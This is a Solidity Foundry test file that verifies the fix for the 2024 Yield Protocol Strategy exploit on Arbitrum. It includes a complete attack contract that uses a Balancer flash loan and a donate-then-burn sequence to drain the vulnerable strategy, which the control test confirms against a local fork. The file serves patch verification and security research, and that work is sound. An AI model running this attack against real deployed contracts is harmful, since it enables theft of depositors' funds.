// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Yield Protocol Strategy exploit (Arbitrum, April 2024).
//
// The fix (patch/fix.diff) is Yield's own "fix: burn bug" commit
// (yieldprotocol/strategy-v2@8571b75): the INVESTED burn() pays out
// poolCached_ * burnt / totalSupply_ instead of pool.balanceOf(address(this)) * burnt / totalSupply_.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-04-Yield_exp --match-path test/Yield_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IYieldStrategyLike is IERC20Like {
    function mint(address to) external returns (uint256);
    function burn(address to) external returns (uint256);
    function mintDivested(address to) external returns (uint256);
    function burnDivested(address to) external returns (uint256);
    function poolCached() external view returns (uint256);
}

interface IBalancerVaultLike {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

IYieldStrategyLike constant YS1 = IYieldStrategyLike(0x7012aF43F8a3c1141Ee4e955CC568Ad2af59C3fa); // pool token (divested)
IYieldStrategyLike constant YS2 = IYieldStrategyLike(0x3b4FFD93CE5fCf97e61AA8275Ec241C76cC01a47); // vulnerable INVESTED strategy
IBalancerVaultLike constant BALANCER = IBalancerVaultLike(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IERC20Like constant USDC = IERC20Like(0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);

/// The DeFiHackLabs attack from test/Yield_exp.sol, moved into its own contract so it can run
/// against both versions. Same calls, same amounts.
contract YieldAttacker {
    function run() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(USDC);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 400_000 * 1e6;
        BALANCER.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] calldata, uint256[] calldata amounts, uint256[] calldata, bytes calldata)
        external
    {
        USDC.transfer(address(YS1), 308_000 * 1e6);
        YS1.mintDivested(address(this)); // mint pool tokens with USDC

        uint256 transferAmount = YS1.balanceOf(address(this)) / 2;
        YS1.transfer(address(YS2), transferAmount);
        YS2.mint(address(YS2)); // mint strategy tokens

        YS1.transfer(address(YS2), YS1.balanceOf(address(this))); // donate pool tokens to the strategy
        YS2.burn(address(this)); // burn strategy tokens to get pool tokens

        YS2.mint(address(YS2)); // recover donated pool tokens
        YS2.burn(address(this));

        YS1.transfer(address(YS1), YS1.balanceOf(address(this)));
        YS1.burnDivested(address(this)); // burn pool tokens to USDC

        USDC.transfer(address(BALANCER), amounts[0]);
    }
}

contract YieldPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x3b4ffd93ce5fcf97e61aa8275ec241c76cc01a47.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 206_219_811);
        vm.label(address(YS1), "YieldStrategy_1");
        vm.label(address(YS2), "YieldStrategy_2");
        vm.label(address(BALANCER), "Balancer");
        vm.label(address(USDC), "USDC");
    }

    function _applyPatch() internal {
        vm.etch(address(YS2), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched strategy is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsStrategy() public {
        uint256 vaultBefore = YS1.balanceOf(address(YS2));
        YieldAttacker attacker = new YieldAttacker();
        attacker.run();
        uint256 profit = USDC.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", profit, 6);
        emit log_named_decimal_uint("vulnerable: YS2 pool tokens before", vaultBefore, 6);
        emit log_named_decimal_uint("vulnerable: YS2 pool tokens after", YS1.balanceOf(address(YS2)), 6);
        assertGt(profit, 95_000 * 1e6, "vulnerable strategy should be drained");
    }

    /// The patched strategy: the same attack can no longer repay its flash loan, the whole
    /// transaction reverts and the strategy keeps its pool tokens and its accounting.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultBefore = YS1.balanceOf(address(YS2));
        uint256 cachedBefore = YS2.poolCached();
        uint256 supplyBefore = YS2.totalSupply();

        YieldAttacker attacker = new YieldAttacker();
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: YS2 pool tokens", YS1.balanceOf(address(YS2)), 6);
        emit log_named_decimal_uint("patched: YS2 poolCached", YS2.poolCached(), 6);
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(YS1.balanceOf(address(YS2)), vaultBefore, "strategy keeps its pool tokens");
        assertEq(YS2.poolCached(), cachedBefore, "accounting untouched");
        assertEq(YS2.totalSupply(), supplyBefore, "share supply untouched");
    }

    /// Even if the attacker brings its own capital (no flash loan to repay), donate-then-burn
    /// returns no more pool tokens than it put in: the donation stays with the other holders.
    function test_patched_donateThenBurnReturnsNoSurplus() public {
        _applyPatch();
        address attacker = makeAddr("attacker");
        deal(address(USDC), attacker, 308_000 * 1e6);
        uint256 vaultBefore = YS1.balanceOf(address(YS2));

        vm.startPrank(attacker);
        USDC.transfer(address(YS1), 308_000 * 1e6);
        YS1.mintDivested(attacker);
        uint256 poolIn = YS1.balanceOf(attacker);
        YS1.transfer(address(YS2), poolIn / 2);
        YS2.mint(address(YS2));
        YS1.transfer(address(YS2), YS1.balanceOf(attacker)); // donation
        YS2.burn(attacker);
        YS2.mint(address(YS2));
        YS2.burn(attacker);
        vm.stopPrank();

        uint256 poolOut = YS1.balanceOf(attacker);
        emit log_named_decimal_uint("patched: pool tokens in", poolIn, 6);
        emit log_named_decimal_uint("patched: pool tokens out", poolOut, 6);
        assertLe(poolOut, poolIn, "no surplus pool tokens");
        assertGe(YS1.balanceOf(address(YS2)), vaultBefore, "honest holders' pool tokens stay in the strategy");
    }

    /// The patch keeps the strategy working: an honest mint followed by a burn returns the
    /// deposit (minus rounding) and keeps poolCached equal to the strategy's pool balance.
    function test_patched_mintBurnRoundTrip() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USDC), alice, 10_000 * 1e6);

        vm.startPrank(alice);
        USDC.transfer(address(YS1), 10_000 * 1e6);
        YS1.mintDivested(alice);
        uint256 deposit = YS1.balanceOf(alice);
        YS1.transfer(address(YS2), deposit);
        uint256 shares = YS2.mint(alice);
        assertGt(shares, 0, "shares minted");
        assertEq(YS2.poolCached(), YS1.balanceOf(address(YS2)), "cache tracks balance after mint");

        YS2.transfer(address(YS2), shares);
        uint256 out = YS2.burn(alice);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice deposit", deposit, 6);
        emit log_named_decimal_uint("patched: alice withdrew", out, 6);
        assertEq(YS1.balanceOf(alice), out, "burn paid alice");
        assertLe(out, deposit, "no more than deposited");
        assertApproxEqAbs(out, deposit, 2, "deposit back up to rounding");
        assertEq(YS2.poolCached(), YS1.balanceOf(address(YS2)), "cache tracks balance after burn");
    }
}
